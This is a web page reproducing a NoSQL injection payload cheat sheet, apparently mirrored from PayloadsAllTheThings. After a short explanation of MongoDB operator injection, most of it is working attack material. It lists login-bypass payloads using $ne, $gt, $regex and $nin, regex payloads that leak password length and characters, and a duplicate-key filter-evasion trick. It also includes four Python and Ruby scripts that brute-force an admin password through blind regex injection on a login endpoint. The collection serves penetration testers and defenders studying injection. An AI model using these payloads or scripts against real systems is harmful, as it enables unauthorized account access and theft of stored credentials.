# NoSQL Injection

Source page: https://hexbrainai.com/payloads/NoSQL%20Injection

## Overview

> NoSQL databases provide looser consistency restrictions than traditional SQL databases. By requiring fewer relational constraints and consistency checks, NoSQL databases often offer performance and scaling benefits. Yet these databases are still potentially vulnerable to injection attacks, even if they aren't using the traditional SQL syntax.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#nosql-injection

## Tools

- codingo/NoSQLmap - Automated NoSQL database enumeration and web application exploitation tool
- digininja/nosqlilab - A lab for playing with NoSQL Injection
- matrix/Burp-NoSQLiScanner - This extension provides a way to discover NoSQL injection vulnerabilities.

Sources:
- https://github.com/codingo/NoSQLMap
- https://github.com/digininja/nosqlilab
- https://github.com/matrix/Burp-NoSQLiScanner
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#tools

## Methodology

NoSQL injection occurs when an attacker manipulates queries by injecting malicious input into a NoSQL database query. Unlike SQL injection, NoSQL injection often exploits JSON-based queries and operators like
$ne
,
$gt
,
$regex
, or
$where
in MongoDB.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#methodology

## Methodology > Operator Injection

| Operator | Description |
| --- | --- |
| $ne | not equal |
| $regex | regular expression |
| $gt | greater than |
| $lt | lower than |
| $nin | not in |

Example: A web application has a product search feature

javascript
Copy

```
db.products.find({ "price": userInput })
```

An attacker can inject a NoSQL query:
{ "$gt": 0 }
.

javascript
Copy

```
db.products.find({ "price": { "$gt": 0 } })
```

Instead of returning a specific product, the database returns all products with a price greater than zero, leaking data.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#operator-injection

## Methodology > Authentication Bypass

Basic authentication bypass using not equal (
$ne
) or greater (
$gt
)

- HTTP data ps1 4 lines Copy 1 2 3 4 username[$ne]=toto&password[$ne]=toto login[$regex]=a.*&pass[$ne]=lol login[$gt]=admin&login[$lt]=test&pass[$ne]=1 login[$nin][]=admin&login[$nin][]=test&pass[$ne]=toto
- JSON data json 4 lines Copy 1 2 3 4 { "username" : { "$ne" : null } , "password" : { "$ne" : null } } { "username" : { "$ne" : "foo" } , "password" : { "$ne" : "bar" } } { "username" : { "$gt" : undefined } , "password" : { "$gt" : undefined } } { "username" : { "$gt" : "" } , "password" : { "$gt" : "" } }

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#authentication-bypass

## Methodology > Extract Length Information

Inject a payload using the $regex operator. The injection will work when the length is correct.

ps1
2 lines
Copy

```
username[$ne]=toto&password[$regex]=.{1}
username[$ne]=toto&password[$regex]=.{3}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#extract-length-information

## Methodology > Extract Data Information

Extract data with "
$regex
" query operator.

- HTTP data ps1 6 lines Copy 1 2 3 4 5 6 username[$ne]=toto&password[$regex]=m.{2} username[$ne]=toto&password[$regex]=md.{1} username[$ne]=toto&password[$regex]=mdp username[$ne]=toto&password[$regex]=m.* username[$ne]=toto&password[$regex]=md.*
- JSON data json 3 lines Copy 1 2 3 { "username" : { "$eq" : "admin" } , "password" : { "$regex" : "^m" } } { "username" : { "$eq" : "admin" } , "password" : { "$regex" : "^md" } } { "username" : { "$eq" : "admin" } , "password" : { "$regex" : "^mdp" } }

Extract data with "
$in
" query operator.

json
Copy

```
{"username":{"$in":["Admin", "4dm1n", "admin", "root", "administrator"]},"password":{"$gt":""}}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#extract-data-information

## Methodology > WAF and Filters

Remove pre-condition
:

In MongoDB, if a document contains duplicate keys, only the last occurrence of the key will take precedence.

javascript
Copy

```
{"id":"10", "id":"100"} 
```

In this case, the final value of "id" will be "100".

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#waf-and-filters

## Blind NoSQL > POST with JSON Body

Python script:

python
19 lines
Copy

```
import requests
import urllib3
import string
import urllib
urllib3.disable_warnings()

username="admin"
password=""
u="http://example.org/login"
headers={'content-type': 'application/json'}

while True:
    for c in string.printable:
        if c not in ['*','+','.','?','|']:
            payload='{"username": {"$eq": "%s"}, "password": {"$regex": "^%s" }}' % (username, password + c)
            r = requests.post(u, data = payload, headers = headers, verify = False, allow_redirects = False)
            if 'OK' in r.text or r.status_code == 302:
                print("Found one more char : %s" % (password+c))
                password += c
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#post-with-json-body

## Blind NoSQL > POST with urlencoded Body

Python script:

python
19 lines
Copy

```
import requests
import urllib3
import string
import urllib
urllib3.disable_warnings()

username="admin"
password=""
u="http://example.org/login"
headers={'content-type': 'application/x-www-form-urlencoded'}

while True:
    for c in string.printable:
        if c not in ['*','+','.','?','|','&','$']:
            payload='user=%s&pass[$regex]=^%s&remember=on' % (username, password + c)
            r = requests.post(u, data = payload, headers = headers, verify = False, allow_redirects = False)
            if r.status_code == 302 and r.headers['Location'] == '/dashboard':
                print("Found one more char : %s" % (password+c))
                password += c
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#post-with-urlencoded-body

## Blind NoSQL > GET

Python script:

python
18 lines
Copy

```
import requests
import urllib3
import string
import urllib
urllib3.disable_warnings()

username='admin'
password=''
u='http://example.org/login'

while True:
  for c in string.printable:
    if c not in ['*','+','.','?','|', '#', '&', '$']:
      payload=f"?username={username}&password[$regex]=^{password + c}"
      r = requests.get(u + payload)
      if 'Yeah' in r.text:
        print(f"Found one more char : {password+c}")
        password += c
```

Ruby script:

ruby
22 lines
Copy

```
require 'httpx'

username = 'admin'
password = ''
url = 'http://example.org/login'
# CHARSET = (?!..?~).to_a # all ASCII printable characters
CHARSET = [*'0'..'9',*'a'..'z','-'] # alphanumeric + '-'
GET_EXCLUDE = ['*','+','.','?','|', '#', '&', '$']
session = HTTPX.plugin(:persistent)

while true
  CHARSET.each do |c|
    unless GET_EXCLUDE.include?(c)
      payload = "?username=#{username}&password[$regex]=^#{password + c}"
      res = session.get(url + payload)
      if res.body.to_s.match?('Yeah')
        puts "Found one more char : #{password + c}"
        password += c
      end
    end
  end
end
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md#get
